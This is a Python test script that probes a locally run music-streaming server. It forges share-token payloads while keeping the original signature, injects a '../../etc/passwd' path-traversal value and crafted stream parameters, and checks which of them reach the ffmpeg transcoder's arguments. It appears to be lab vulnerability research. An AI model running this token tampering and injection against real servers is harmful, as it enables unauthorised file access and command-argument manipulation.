import json, subprocess, time, base64, hmac, hashlib

B = "http://127.0.0.1:4533"
LOG = "/tmp/ffmpeg-argv.log"

def curl(args, timeout=40):
    return subprocess.run(["curl", "-s", "-m", str(timeout)] + args, capture_output=True).stdout

TOK = json.loads(curl(["-X", "POST", B + "/auth/login", "-H", "Content-Type: application/json",
                       "-d", '{"username":"admin","password":"LabPass123!"}']))["token"]

def api(path, method="GET", body=None):
    a = ["-X", method, B + path, "-H", "x-nd-authorization: Bearer " + TOK]
    if body is not None:
        a += ["-H", "Content-Type: application/json", "-d", json.dumps(body)]
    return curl(a)

songs = json.loads(api("/api/song?_start=0&_end=20"))
FLAC = [s for s in songs if s["suffix"] == "flac"][0]["id"]

sid = json.loads(api("/api/share", "POST", {"resourceIds": FLAC, "description": "tamper", "format": "mp3", "maxBitRate": 96}))["id"]
m3u = curl([B + "/share/" + sid + "/m3u"]).decode()
tok = [l.strip().rsplit("/", 1)[-1] for l in m3u.splitlines() if "/share/s/" in l][0]

def b64d(s): return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))
def b64e(b): return base64.urlsafe_b64encode(b).decode().rstrip("=")

h, p, s = tok.split(".")
print("original payload:", b64d(p).decode())

# tamper: change format + bitrate, keep signature
pl = json.loads(b64d(p))
for forged in [{"f": "../../etc/passwd", "b": 999}, {"f": "flac", "b": 320}]:
    q = dict(pl); q.update(forged)
    nt = h + "." + b64e(json.dumps(q, separators=(",", ":")).encode()) + "." + s
    open(LOG, "w").close()
    out = curl(["-o", "/tmp/o.bin", "-w", "%{http_code}", B + "/share/s/" + nt])
    time.sleep(0.6)
    log = open(LOG, "rb").read().decode("utf-8", "replace").replace("\x00", " ").strip()
    print("forged claims", forged, "-> HTTP", out.decode(), "| argv:", log or "(none)")

print()
print("== subsonic /rest/stream with auth, timeOffset/format query ==")
for q in ["id=%s&format=mp3&maxBitRate=32" % FLAC, "id=%s&format=mp3&timeOffset=3" % FLAC,
          "id=%s&format=mp3&timeOffset=3&maxBitRate=32" % FLAC, "id=%s&format=mp3&size=evil" % FLAC]:
    open(LOG, "w").close()
    out = curl(["-o", "/tmp/o.bin", "-w", "%{http_code}", B + "/rest/stream?" + q + "&u=admin&p=LabPass123!&v=1.16.1&c=lab"])
    time.sleep(0.8)
    log = open(LOG, "rb").read().decode("utf-8", "replace").replace("\x00", " ").strip()
    print("  ", q, "-> HTTP", out.decode(), "| argv:", log.replace("\n", " ") or "(none)")

print()
print("== raw log file (od) ==")
print(subprocess.run(["sh", "-c", "od -c /tmp/ffmpeg-argv.log | head -20"], capture_output=True).stdout.decode())
